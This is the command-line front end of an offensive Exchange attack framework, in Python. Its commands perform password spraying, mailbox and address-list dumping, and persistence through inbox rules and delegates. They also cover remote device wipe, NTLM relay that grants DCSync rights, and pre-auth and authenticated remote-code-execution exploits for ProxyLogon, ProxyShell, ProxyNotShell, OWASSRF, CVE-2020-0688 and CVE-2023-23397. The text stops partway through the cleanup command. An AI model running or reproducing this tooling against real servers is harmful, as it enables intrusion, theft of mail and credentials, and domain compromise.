"""Command line interface."""

from __future__ import annotations

import json
import traceback
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import click

from . import __version__
from .autodiscover import AutodiscoverClient
from .core import (
    DEFAULT_UA,
    UI,
    ConfigurationError,
    Credential,
    ExDumperError,
    Target,
    TargetOptions,
    Workspace,
    set_ui,
)
from .ews import EWSClient
from .exploits import EXPLOITS
from .exploits.common import ExploitContext
from .exploits.proxylogon import ProxyLogonExploit
from .exploits.proxyshell import ProxyShellExploit
from .exploits.viewstate import ViewStateExploit
from .http import ExchangeSession
from .post import (
    create_rule,
    dump_gal,
    dump_mailbox,
    list_delegates,
    list_folders,
    list_rules,
    search_mailbox,
)
from .psrp import PSRPClient
from .recon import Fingerprinter, vulnerability_flags
from .report import write_report
from .shell import WebShell
from .smtp import SmtpClient
from .spray import VALIDATORS, Sprayer, load_users, validate
from .utils import human_size, parse_duration, truncate


@dataclass
class AppContext:
    ui: UI
    target: Target | None
    credential: Credential | None
    workspace: Workspace | None
    options: dict[str, Any]
    output_dir: str | None

    def require_target(self) -> Target:
        if self.target is None:
            raise ConfigurationError("--target is required")
        return self.target

    def require_session(self, target: Target | None = None) -> ExchangeSession:
        return ExchangeSession(self.require_target() if target is None else target, self.credential, ui=self.ui, workspace=self.workspace)

    def require_credential(self) -> Credential:
        if self.credential is None:
            raise ConfigurationError("credentials are required (--username/--password or --nt-hash)")
        return self.credential

    def ews(self, mailbox: str | None = None, *, impersonate: str | None = None) -> EWSClient:
        target = self.require_target()
        session = self.require_session(target)
        if self.options.get("impersonate") and mailbox and not impersonate:
            impersonate, mailbox = mailbox, None
        return EWSClient(
            session,
            target,
            version=self.options.get("ews_version", "Exchange2016"),
            impersonate=impersonate,
            mailbox=mailbox,
            ui=self.ui,
        )

    def ps(self) -> PSRPClient:
        target = self.require_target()
        return PSRPClient(self.require_session(target), target.powershell_url, ui=self.ui)

    def save_json(self, name: str, payload: Any) -> None:
        if self.workspace is not None:
            self.workspace.save_json(name, payload)


def _pass_ctx(ctx) -> AppContext:
    return ctx.obj  # type: ignore[no-any-return]


def _mailbox(ctx: AppContext) -> str | None:
    return ctx.options.get("mailbox") or None


def _out(ctx: AppContext, payload: Any) -> None:
    ctx.ui.emit(payload)


# ---------------------------------------------------------------------------
# Root group
# ---------------------------------------------------------------------------


@click.group(context_settings={"help_option_names": ["-h", "--help"], "max_content_width": 120})
@click.version_option(__version__, "-V", "--version")
@click.option("-t", "--target", help="Exchange endpoint (URL, host or host:port)")
@click.option("-u", "--username", help="Account name (DOMAIN\\user, user@domain or user)")
@click.option("-p", "--password", help="Password")
@click.option("-H", "--nt-hash", "--hash", "nt_hash", help="NT hash for pass-the-hash")
@click.option("-d", "--domain", help="NetBIOS or DNS domain")
@click.option("--auth", "auth_mode", default="ntlm", type=click.Choice(["ntlm", "basic", "kerberos", "oauth"]))
@click.option("--token", help="OAuth bearer token")
@click.option("--verify/--no-verify", default=False, help="Verify TLS certificates (default: off)")
@click.option("--proxy", help="HTTP(S) proxy URL")
@click.option("--timeout", default=30.0, type=float, show_default=True)
@click.option("--delay", default="0", help="Delay between requests (e.g. 250ms, 30s)")
@click.option("--jitter", default="0", help="Random extra delay per request")
@click.option("--retries", default=2, type=int, show_default=True)
@click.option("--user-agent", default=DEFAULT_UA, show_default=False)
@click.option("--vdir-prefix", default="", help="Prefix if Exchange is published under a sub-path")
@click.option("--ews-version", default="Exchange2016", help="RequestServerVersion for EWS")
@click.option("--mailbox", help="Target mailbox (delegate by default)")
@click.option("--impersonate", is_flag=True, help="Use the ExchangeImpersonation header for --mailbox")
@click.option("-o", "--output", "output_dir", help="Workspace directory (default: ./results)")
@click.option("--json", "json_mode", is_flag=True, help="Machine readable output")
@click.option("-v", "--verbose", count=True, help="Increase verbosity (-vv for debug)")
@click.option("--no-color", is_flag=True)
@click.pass_context
def main(
    ctx,
    target,
    username,
    password,
    nt_hash,
    domain,
    auth_mode,
    token,
    verify,
    proxy,
    timeout,
    delay,
    jitter,
    retries,
    user_agent,
    vdir_prefix,
    ews_version,
    mailbox,
    impersonate,
    output_dir,
    json_mode,
    verbose,
    no_color,
):
    """Exchange attack-surface framework: recon, exploitation and post-exploitation."""
    ui = UI(verbosity=verbose, json_mode=json_mode, no_color=no_color)
    set_ui(ui)
    try:
        credential = Credential.from_options(
            username, password, domain, nt_hash, auth=auth_mode, token=token
        )
    except ConfigurationError as exc:
        raise click.UsageError(str(exc)) from exc
    target_obj: Target | None = None
    workspace: Workspace | None = None
    if target:
        target_obj = Target(target)
        TargetOptions(
            verify=verify,
            timeout=timeout,
            proxy=proxy,
            user_agent=user_agent,
            retries=retries,
            delay=parse_duration(delay),
            jitter=parse_duration(jitter),
            vdir_prefix=vdir_prefix,
        ).apply(target_obj)
        workspace = Workspace.create(output_dir, target_obj)
        workspace.state_set("target", target_obj.url)
    ctx.obj = AppContext(
        ui=ui,
        target=target_obj,
        credential=credential,
        workspace=workspace,
        options={
            "ews_version": ews_version,
            "mailbox": mailbox,
            "impersonate": impersonate,
            "verbose": verbose,
            "json": json_mode,
        },
        output_dir=output_dir,
    )
    if workspace and not json_mode:
        ui.verbose(f"workspace: {workspace.root}")


def _parse_ps_args(args: list[str]) -> list[tuple[str, Any]]:
    """Convert CLI tokens into PSRP ``(name, value)`` argument pairs.

    Supports ``-Name Value``, ``-Name:Value`` (including ``-Confirm:$false``)
    and value-less switches.
    """
    parsed: list[tuple[str, Any]] = []
    index = 0
    while index < len(args):
        token = args[index]
        if token.startswith("-") and len(token) > 1 and token[1].isalpha():
            name, separator, value = token.partition(":")
            if separator:
                parsed.append((name, _coerce_ps_value(value)))
                index += 1
            elif index + 1 < len(args) and not args[index + 1].startswith("-"):
                parsed.append((token, args[index + 1]))
                index += 2
            else:
                parsed.append((token, None))
                index += 1
        else:
            parsed.append(("", token))
            index += 1
    return parsed


def _coerce_ps_value(value: str) -> Any:
    lowered = value.lower()
    if lowered in ("$true", "true"):
        return True
    if lowered in ("$false", "false"):
        return False
    return value


def _handle_error(ctx: AppContext, exc: Exception) -> None:
    hint = getattr(exc, "hint", None)
    if ctx.ui.json_mode:
        ctx.ui.emit({"error": str(exc), "hint": hint})
    else:
        ctx.ui.error(str(exc))
        if hint:
            ctx.ui.info(f"hint: {hint}")
    if ctx.options.get("verbose", 0) >= 2:
        traceback.print_exc()


# ---------------------------------------------------------------------------
# Recon
# ---------------------------------------------------------------------------


@main.command("scan")
@click.option("--all-vdirs", is_flag=True, help="Probe every known virtual directory")
@click.pass_context
def cmd_scan(ctx, all_vdirs):
    """Fingerprint the Exchange deployment and enumerate its attack surface."""
    app = _pass_ctx(ctx)
    try:
        session = app.require_session()
        fingerprinter = Fingerprinter(session, app.require_target(), ui=app.ui)
        result = fingerprinter.run(include_all_vdirs=all_vdirs)
        flags = vulnerability_flags(result["version"].get("build", ""))
        result["cve_hints"] = flags
        if app.workspace:
            app.workspace.save_json("scan.json", result)
            app.workspace.state_set("scan", result)
        if app.ui.json_mode:
            _out(app, result)
            return
        app.ui.banner(__version__)
        version = result["version"]
        app.ui.kv("Target", app.require_target().url)
        app.ui.kv("Build", version.get("build") or "<unknown>")
        app.ui.kv("Product", f"{version.get('product', '?')} {version.get('cu', '')}".strip())
        app.ui.kv("Frontend", result.get("fe_server") or "-")
        if app.require_target().scheme == "https":
            app.ui.kv("TLS", f"{result['tls'].get('subject', '')} (issuer {result['tls'].get('issuer', '')})")
        rows = []
        for vdir in result["vdirs"]:
            auth = ",".join(vdir["auth"]) or "-"
            rows.append((vdir["path"], vdir["status"], auth, vdir["name"]))
        app.ui.table("Virtual directories", ("Path", "Status", "Auth", "Service"), rows)
        caps = result["capabilities"]
        app.ui.kv("Capabilities", ", ".join(k for k, v in caps.items() if v) or "-")
        if flags:
            app.ui.table("CVE hints (build based)", ("CVE", "Possibly vulnerable"), [(k, "yes" if v else "no") for k, v in flags.items()])
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("autodiscover")
@click.option("--email", help="Mailbox to look up (defaults to the authenticated user)")
@click.pass_context
def cmd_autodiscover(ctx, email):
    """Query Autodiscover for internal URLs, LegacyDN and protocol settings."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        session = app.require_session()
        client = AutodiscoverClient(session, target, ui=app.ui)
        address = email or (app.credential.upn if app.credential else "")
        if not address:
            raise ConfigurationError("--email is required when no credentials are supplied")
        result = client.discover(address)
        if result is None:
            raise ExDumperError("autodiscover returned no usable response")
        payload = result.to_dict()
        if app.workspace:
            app.workspace.save_json("autodiscover.json", payload)
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.kv("Email", result.email)
        app.ui.kv("LegacyDN", result.legacy_dn or "-")
        app.ui.kv("Server", result.server or "-")
        app.ui.kv("EWS", result.ews_url or "-")
        app.ui.kv("OAB", result.oab_url or "-")
        rows = [
            (p.type, p.server, p.ews_url or p.internal_url or p.external_url)
            for p in result.protocols
        ]
        app.ui.table("Protocols", ("Type", "Server", "URL"), rows)
        srv = client.srv_records(address.split("@")[-1]) if "@" in address else []
        if srv:
            app.ui.table("Autodiscover SRV", ("Record",), [(s,) for s in srv])
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("validate")
@click.option("--protocols", default="owa,ews,autodiscover,activesync", help="Comma separated validators")
@click.pass_context
def cmd_validate(ctx, protocols):
    """Validate credentials against every client-access protocol."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        credential = app.require_credential()
        results = validate(target, credential, protocols.split(","), app.ui)
        payload = [r.to_dict() for r in results]
        if app.workspace:
            app.workspace.save_json("validation.json", payload)
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.table("Credential validation", ("Protocol", "Valid", "Detail"), [(r.protocol, "yes" if r.valid else "no", r.detail) for r in results])
        if any(r.valid for r in results):
            app.ui.good("credentials accepted")
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("spray")
@click.option("--users", "users_file", required=True, help="File with one account per line")
@click.option("--password", "passwords", multiple=True, help="Password(s) to spray")
@click.option("--protocol", default="owa", type=click.Choice(sorted(VALIDATORS)))
@click.option("--delay", "delay", default="30s", help="Delay between attempts")
@click.option("--attempts", default=2, type=int, help="Maximum attempts per account")
@click.option("--stop-after", default=0, type=int, help="Stop after N failures (0 = never)")
@click.pass_context
def cmd_spray(ctx, users_file, passwords, protocol, delay, attempts, stop_after):
    """Password spraying with lockout protection."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        users = load_users(users_file)
        if not users:
            raise ConfigurationError(f"no users loaded from {users_file}")
        if not passwords:
            raise ConfigurationError("at least one --password is required")
        sprayer = Sprayer(
            target,
            users,
            passwords,
            protocol=protocol,
            domain=app.credential.domain if app.credential else "",
            delay=parse_duration(delay),
            attempts_per_user=attempts,
            stop_after_failures=stop_after,
            ui=app.ui,
            workspace=app.workspace,
        )
        stats = sprayer.run()
        payload = {
            "users": stats.users,
            "attempts": stats.attempts,
            "failures": stats.failures,
            "locked": sorted(stats.locked),
            "valid": [r.to_dict() for r in stats.valid],
            "elapsed": round(stats.elapsed, 1),
        }
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.kv("Attempts", stats.attempts)
        app.ui.kv("Valid credentials", len(stats.valid))
        app.ui.kv("Locked/throttled", len(stats.locked))
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("gal")
@click.option("--limit", default=5000, type=int)
@click.pass_context
def cmd_gal(ctx, limit):
    """Dump the Global Address List through EWS."""
    app = _pass_ctx(ctx)
    try:
        ews = app.ews(mailbox=_mailbox(app))
        entries = dump_gal(ews, app.workspace, limit=limit, ui=app.ui)
        if app.ui.json_mode:
            _out(app, entries)
            return
        rows = [(e.get("email", ""), e.get("name", ""), e.get("title", ""), e.get("department", "")) for e in entries[:60]]
        app.ui.table(f"GAL ({len(entries)} entries, first 60)", ("Email", "Name", "Title", "Department"), rows)
        if app.workspace:
            app.ui.good(f"saved to {app.workspace.root / 'loot' / 'gal.json'}")
    except ExDumperError as exc:
        _handle_error(app, exc)


# ---------------------------------------------------------------------------
# Mailbox
# ---------------------------------------------------------------------------


@main.group("mailbox")
def mailbox_group():
    """Mailbox access, search and persistence."""


@mailbox_group.command("folders")
@click.pass_context
def mb_folders(ctx):
    app = _pass_ctx(ctx)
    try:
        ews = app.ews(mailbox=_mailbox(app))
        folders = list_folders(ews, _mailbox(app))
        payload = [f.__dict__ for f in folders]
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.table(
            "Folders",
            ("Path", "Items", "Unread", "Class"),
            [(f.path, f.total_count, f.unread_count, f.folder_class) for f in folders],
        )
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("dump")
@click.option("--folder", "folders", multiple=True, help="Folder name/path (repeatable)")
@click.option("--limit", default=500, type=int, help="Items per folder (0 = unlimited)")
@click.option("--since", help="Only items received after this date (YYYY-MM-DD)")
@click.option("--until", help="Only items received before this date")
@click.option("--no-attachments", is_flag=True, help="Do not extract attachments")
@click.pass_context
def mb_dump(ctx, folders, limit, since, until, no_attachments):
    """Dump a mailbox to EML + JSON (MIME fidelity, real attachments)."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        if app.workspace is None:
            raise ConfigurationError("a workspace is required (use -o)")
        app.ui.info(f"dumping mailbox {mailbox or 'self'} -> {app.workspace.root}")
        stats = dump_mailbox(
            ews,
            app.workspace,
            mailbox=mailbox,
            folders=list(folders) or None,
            limit=limit,
            since=_parse_date(since),
            until=_parse_date(until),
            extract_attachments=not no_attachments,
            ui=app.ui,
        )
        if app.ui.json_mode:
            _out(app, stats.to_dict())
            return
        app.ui.table(
            "Dump summary",
            ("Folders", "Items", "Attachments", "Size", "Errors"),
            [(stats.folders, stats.items, stats.attachments, human_size(stats.bytes), stats.errors)],
        )
        app.ui.good(f"output: {app.workspace.root / 'mailbox'}")
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("search")
@click.option("--query", help="AQS query (e.g. 'from:cfo subject:invoice')")
@click.option("--folder", default="inbox")
@click.option("--from", "sender", help="Sender substring")
@click.option("--subject", help="Subject substring")
@click.option("--since", help="Received after (YYYY-MM-DD)")
@click.option("--has-attachments", is_flag=True)
@click.option("--limit", default=100, type=int)
@click.pass_context
def mb_search(ctx, query, folder, sender, subject, since, has_attachments, limit):
    """Search a mailbox with AQS or structured restrictions."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        items = search_mailbox(
            ews,
            query=query,
            folder=folder,
            limit=limit,
            mailbox=mailbox,
            sender=sender,
            subject=subject,
            since=_parse_date(since),
            has_attachments=has_attachments,
        )
        payload = [item.to_dict() for item in items]
        if app.workspace:
            app.workspace.save_json("search_results.json", payload)
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.table(
            f"Results ({len(items)})",
            ("Received", "From", "Subject", "Att"),
            [(i.received[:19], truncate(i.sender, 32), truncate(i.subject, 60), "yes" if i.has_attachments else "") for i in items],
        )
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("rules")
@click.option("--action", "action", type=click.Choice(["list", "create", "delete", "enable", "disable"]), default="list")
@click.option("--name", default=".")
@click.option("--subject-word", "subject_words", multiple=True)
@click.option("--body-word", "body_words", multiple=True)
@click.option("--forward-to", multiple=True)
@click.option("--redirect-to", multiple=True)
@click.option("--move-to", default="")
@click.option("--mark-read", is_flag=True)
@click.option("--delete-message", is_flag=True)
@click.option("--rule-id", default="")
@click.pass_context
def mb_rules(ctx, action, name, subject_words, body_words, forward_to, redirect_to, move_to, mark_read, delete_message, rule_id):
    """List or install inbox rules (server-side persistence)."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        if action == "list":
            data = list_rules(ews, mailbox)
            if app.ui.json_mode:
                _out(app, data)
                return
            rows = [
                (r["name"] or "(hidden)", "yes" if r["enabled"] == "true" else "no", json.dumps(r["actions"], default=str)[:80])
                for r in data.get("rules", [])
            ]
            app.ui.table("Inbox rules", ("Name", "Enabled", "Actions"), rows)
        elif action == "create":
            create_rule(
                ews,
                name=name,
                subject_words=subject_words,
                body_words=body_words,
                forward_to=forward_to,
                redirect_to=redirect_to,
                move_to=move_to,
                mark_read=mark_read,
                delete=delete_message,
                mailbox=mailbox,
            )
            app.ui.good(f"rule {name!r} created for {mailbox or 'self'}")
        elif action == "delete":
            if not rule_id:
                raise ConfigurationError("--rule-id is required")
            ews.delete_rule(rule_id, mailbox)
            app.ui.good("rule deleted")
        else:
            if not rule_id:
                raise ConfigurationError("--rule-id is required")
            ews.set_rule_enabled(rule_id, action == "enable", mailbox)
            app.ui.good(f"rule {rule_id} {action}d")
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("delegates")
@click.option("--action", "action", type=click.Choice(["list", "add"]), default="list")
@click.option("--delegate", default="", help="Delegate SMTP address for --action add")
@click.option("--permission", default="Editor", type=click.Choice(["Reviewer", "Author", "Editor", "PublishingEditor", "Owner"]))
@click.pass_context
def mb_delegates(ctx, action, delegate, permission):
    """Inspect or grant Exchange delegate (calendar) permissions."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        if action == "list":
            data = list_delegates(ews, mailbox)
            if app.ui.json_mode:
                _out(app, data)
                return
            rows = [(d["user"], json.dumps(d["permissions"], default=str)[:80]) for d in data]
            app.ui.table("Delegates", ("User", "Permissions"), rows)
        else:
            if not delegate:
                raise ConfigurationError("--delegate is required")
            ews.add_delegate(delegate, mailbox=mailbox, permission_level=permission)
            app.ui.good(f"{delegate} added as delegate on {mailbox or 'self'}")
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("oof")
@click.option("--action", "action", type=click.Choice(["get", "set"]), default="get")
@click.option("--state", default="Enabled", type=click.Choice(["Enabled", "Disabled", "Scheduled"]))
@click.option("--message", default="")
@click.pass_context
def mb_oof(ctx, action, state, message):
    """Read or set out-of-office settings (useful for validation/phishing)."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        if action == "get":
            data = ews.get_oof(mailbox)
            if app.ui.json_mode:
                _out(app, data)
                return
            for key, value in data.items():
                app.ui.kv(key, truncate(str(value), 100))
        else:
            ews.set_oof(state, message, mailbox)
            app.ui.good("out-of-office settings updated")
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("send")
@click.option("--to", "recipients", required=True, help="Comma separated recipients")
@click.option("--subject", required=True)
@click.option("--body", required=True)
@click.option("--attachment", "attachments", multiple=True, help="File to attach")
@click.option("--html", is_flag=True)
@click.pass_context
def mb_send(ctx, recipients, subject, body, attachments, html):
    """Send mail from (or on behalf of) the mailbox."""
    app = _pass_ctx(ctx)
    try:
        mailbox = _mailbox(app)
        ews = app.ews(mailbox=mailbox)
        files = []
        for path in attachments:
            files.append((Path(path).name, Path(path).read_bytes()))
        ews.send_message(
            [r.strip() for r in recipients.split(",") if r.strip()],
            subject=subject,
            body=body,
            body_type="HTML" if html else "Text",
            attachments=files,
            from_address=mailbox,
        )
        app.ui.good("message sent")
    except (ExDumperError, OSError) as exc:
        _handle_error(app, exc)


@mailbox_group.command("export")
@click.option("--file-path", required=True, help="UNC path or local path for the PST")
@click.option("--folders", default="#All#")
@click.option("--name", default=None)
@click.pass_context
def mb_export(ctx, file_path, folders, name):
    """Request a PST export through Exchange PowerShell (MRS)."""
    app = _pass_ctx(ctx)
    try:
        from .post import export_mailbox

        mailbox = _mailbox(app) or app.require_credential().upn
        ps = app.ps()
        output = export_mailbox(ps, mailbox, file_path, folders=folders, name=name)
        app.ui.good(output or "export request submitted")
        app.ui.info("track with: exdumper ps Get-MailboxExportRequest")
    except ExDumperError as exc:
        _handle_error(app, exc)


@mailbox_group.command("devices")
@click.option("--wipe", default="", help="Device identity to remotely wipe")
@click.pass_context
def mb_devices(ctx, wipe):
    """List (or wipe) ActiveSync/mobile device partnerships via PowerShell."""
    app = _pass_ctx(ctx)
    try:
        from .post import list_mobile_devices, wipe_device

        ps = app.ps()
        if wipe:
            app.ui.warn(f"issuing remote wipe for {wipe}")
            app.ui.raw(wipe_device(ps, wipe))
            return
        app.ui.raw(list_mobile_devices(ps, _mailbox(app)))
    except ExDumperError as exc:
        _handle_error(app, exc)


# ---------------------------------------------------------------------------
# Exploits
# ---------------------------------------------------------------------------


@main.group("exploit")
def exploit_group():
    """Exploit Exchange vulnerabilities."""


def _run_exploit(app: AppContext, name: str, options: dict[str, Any]) -> None:
    cls = EXPLOITS[name]
    target = app.require_target()
    session = app.require_session(target)
    ctx = ExploitContext(
        target=target,
        session=session,
        ui=app.ui,
        workspace=app.workspace,
        email=options.get("email") or (app.credential.upn if app.credential else ""),
        options=options,
    )
    exploit = cls(ctx)
    result = exploit.run()
    payload = result.to_dict()
    if app.workspace:
        app.workspace.save_json(f"exploit_{name}.json", payload)
    if app.ui.json_mode:
        _out(app, payload)
        return
    for step in result.steps:
        app.ui.good(step)
    if result.success:
        app.ui.panel(json.dumps(result.data, indent=2, default=str), title=f"{name} result")
    else:
        app.ui.error(result.error or "exploit failed")


@exploit_group.command("proxylogon")
@click.option("--email", required=True, help="Any known mailbox address")
@click.option("--backend", help="Force the backend server FQDN")
@click.option("--backend-port", default=444, type=int)
@click.option("--alternate-path", is_flag=True, help="Write to C:\\inetpub\\wwwroot\\aspnet_client")
@click.option("--max-wait", default=30, type=int)
@click.pass_context
def ex_proxylogon(ctx, email, backend, backend_port, alternate_path, max_wait):
    """CVE-2021-26855 + CVE-2021-27065 pre-auth RCE."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(
            app,
            "proxylogon",
            {
                "email": email,
                "backend": backend or "",
                "backend_port": backend_port,
                "alternate_path": alternate_path,
                "max_wait": max_wait,
            },
        )
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("proxyshell")
@click.option("--email", required=True)
@click.option("--alternate-path", is_flag=True)
@click.option("--role", default="Mailbox Import Export")
@click.pass_context
def ex_proxyshell(ctx, email, alternate_path, role):
    """CVE-2021-34473/34523/31207 pre-auth RCE."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(app, "proxyshell", {"email": email, "alternate_path": alternate_path, "role": role})
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("viewstate")
@click.option("--command", help="Command to run as SYSTEM")
@click.pass_context
def ex_viewstate(ctx, command):
    """CVE-2020-0688 ECP ViewState deserialization (authenticated)."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(app, "viewstate", {"command": command})
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("privexchange")
@click.option("--listen", default="0.0.0.0:8000")
@click.option("--callback", help="Address Exchange should connect back to")
@click.option("--timeout", default=120, type=float)
@click.pass_context
def ex_privexchange(ctx, listen, callback, timeout):
    """Coerce the Exchange machine account to authenticate over HTTP."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(app, "privexchange", {"listen": listen, "callback": callback or "", "timeout": timeout})
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("cve-2023-23397")
@click.option("--to", "to", required=True, help="Victim mailbox(es)")
@click.option("--unc", required=True, help="UNC/WebDAV path, e.g. \\\\attacker@80\\share\\alert.wav")
@click.option("--subject", default=None)
@click.pass_context
def ex_23397(ctx, to, unc, subject):
    """CVE-2023-23397 Outlook reminder NTLM leak."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(app, "cve-2023-23397", {"to": to, "unc": unc, "subject": subject or ""})
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("proxyoracle")
@click.option("--cadata", required=True)
@click.option("--cadata-key", required=True)
@click.option("--cadata-iv", required=True)
@click.option("--cadata-sig", required=True)
@click.option("--cadata-ttl", required=True)
@click.option("--workers", default=8, type=int)
@click.pass_context
def ex_proxyoracle(ctx, cadata, cadata_key, cadata_iv, cadata_sig, cadata_ttl, workers):
    """Decrypt captured OWA FBA cookies (CVE-2021-31196)."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(
            app,
            "proxyoracle",
            {
                "cadata": cadata,
                "cadata_key": cadata_key,
                "cadata_iv": cadata_iv,
                "cadata_sig": cadata_sig,
                "cadata_ttl": cadata_ttl,
                "workers": workers,
            },
        )
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("proxynotshell")
@click.option("--email", required=True, help="Any mailbox address (path confusion anchor)")
@click.option("--command", default="", help="Command to execute after a successful gadget run")
@click.option("--max-wait", default=30, type=int)
@click.pass_context
def ex_proxynotshell(ctx, email, command, max_wait):
    """CVE-2022-41040 + 41082 authenticated PSRP deserialization RCE."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(
            app,
            "proxynotshell",
            {"email": email, "command": command, "max_wait": max_wait},
        )
    except ExDumperError as exc:
        _handle_error(app, exc)


@exploit_group.command("owassrf")
@click.option("--email", required=True, help="Any mailbox address (OWA explicit logon path)")
@click.option("--command", default="", help="Command to execute after a successful gadget run")
@click.option("--max-wait", default=30, type=int)
@click.pass_context
def ex_owassrf(ctx, email, command, max_wait):
    """CVE-2022-41080 + 41082 PSRP deserialization RCE via /owa/<email>/powershell."""
    app = _pass_ctx(ctx)
    try:
        _run_exploit(app, "owassrf", {"email": email, "command": command, "max_wait": max_wait})
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("relay")
@click.option("--listen", default="0.0.0.0:8000", help="Address the victim authenticates to")
@click.option("--to", "relay_to", required=True, help="ldap://dc.corp.local or https://exch/ews/exchange.asmx")
@click.option("--action", "action", default="whoami",
              type=click.Choice(["whoami", "grant-dcsync", "revoke-dcsync", "add-computer", "none"]))
@click.option("--grant-user", help="Account that receives DCSync rights (grant-dcsync)")
@click.option("--computer-name", help="Computer account to create (add-computer)")
@click.option("--computer-password", help="Computer account password (add-computer)")
@click.option("--computer-dns", default="", help="dNSHostName for the computer account")
@click.option("--base-dn", default="", help="Domain naming context (auto-discovered)")
@click.option("--coerce", is_flag=True, help="Trigger PrivExchange against the Exchange target first")
@click.option("--callback", help="Callback host for the coercion")
@click.option("--timeout", default=180.0, type=float)
@click.pass_context
def cmd_relay(ctx, listen, relay_to, action, grant_user, computer_name, computer_password, computer_dns, base_dn, coerce, callback, timeout):
    """Relay NTLM to LDAP (PrivExchange -> DCSync) or to Exchange HTTP."""
    app = _pass_ctx(ctx)
    try:
        from .exploits.coerce import _local_ip
        from .relay import RelayServer, build_target

        target = build_target(relay_to, base_dn=base_dn, ui=app.ui)
        server = RelayServer(
            listen,
            target=target,
            action=action,
            options={
                "grant_user": grant_user or "",
                "computer_name": computer_name or "",
                "computer_password": computer_password or "",
                "computer_dns": computer_dns or "",
            },
            ui=app.ui,
        )
        server.start()
        if coerce:
            exchange_target = app.require_target()
            session = app.require_session(exchange_target)
            ews = EWSClient(session, exchange_target, ui=app.ui)
            host, _, port = listen.partition(":")
            callback_url = f"http://{callback or _local_ip()}:{port or 8000}/push"
            app.ui.info(f"coercing Exchange to authenticate to {callback_url}")
            ews.subscribe_push(callback_url, all_folders=True)
            app.ui.good("push subscription created; waiting for the machine account")
        outcome = server.wait(timeout)
        server.stop()
        if outcome is None:
            raise ExDumperError(f"no authentication received within {timeout}s")
        payload = outcome.to_dict()
        if app.workspace:
            app.workspace.save_json("relay.json", payload)
        if app.ui.json_mode:
            _out(app, payload)
            return
        if outcome.success:
            app.ui.good(outcome.output or "relay completed")
            if outcome.identity:
                app.ui.kv("Identity", outcome.identity)
        else:
            app.ui.error(outcome.error or "relay failed")
    except ExDumperError as exc:
        _handle_error(app, exc)


def _resolve_workspace(path: str | Path) -> Workspace:
    root = Path(path)
    if root.is_dir() and not (root / "state.json").exists():
        children = [p for p in root.iterdir() if p.is_dir() and (p / "state.json").exists()]
        if len(children) == 1:
            root = children[0]
        elif children:
            root = max(children, key=lambda p: p.stat().st_mtime)
    if not (root / "state.json").exists() and not (root / "evidence" / "events.jsonl").exists():
        raise ConfigurationError(f"{root} does not look like an ExDumper workspace")
    return Workspace(root)


@main.command("cleanup")
@click.option("-w", "--workspace", "workspace_path", type=click.Path(), help="Workspace to clean")
@click.option("--only", "only", multiple=True,
              type=click.Choice(["proxylogon", "proxyshell", "viewstate", "shell"]),
              help="Limit cleanup to specific artifacts")
@click.option("--dry-run", is_flag=True, help="Show what would be removed without touching the target")
@click.pass_context
def cmd_cleanup(ctx, workspace_path, only, dry_run):
    """Remove exploitation artifacts (OAB URL, export request, role, shells)."""
    app = _pass_ctx(ctx)
    try:
        path = workspace_path or app.output_dir
        if not path:
            raise ConfigurationError("pass the workspace with -w/--workspace (or -o)")
        workspace = _resolve_workspace(path)
        target_url = app.target.url if app.target else workspace.state_get("target")
        if not target_url:
            raise ConfigurationError("the workspace has no target recorded; pass -t")
        target = app.target or Target(target_url)
        session = ExchangeSession(target, app.credential, ui=app.ui, workspace=workspace)
        context = ExploitContext(
            target=target,
            session=session,
            ui=app.ui,
            workspace=workspace,
            email=workspace.state_get("proxyshell", {}).get("email", "") if workspace.state_get("proxyshell") else "",
            options={},
        )
        selected = set(only) if only else {"proxylogon", "proxyshell", "viewstate", "shell"}
        plan: list[dict] = []
        if "proxylogon" in selected and workspace.state_get("proxylogon"):
            plan.append({"artifact": "proxylogon", "action": "restore OAB ExternalUrl + delete shell"})
        if "proxyshell" in selected and workspace.state_get("proxyshell"):
            plan.append({"artifact": "proxyshell", "action": "remove export request, role assignment, draft and shell"})
        if "viewstate" in selected and workspace.state_get("viewstate"):
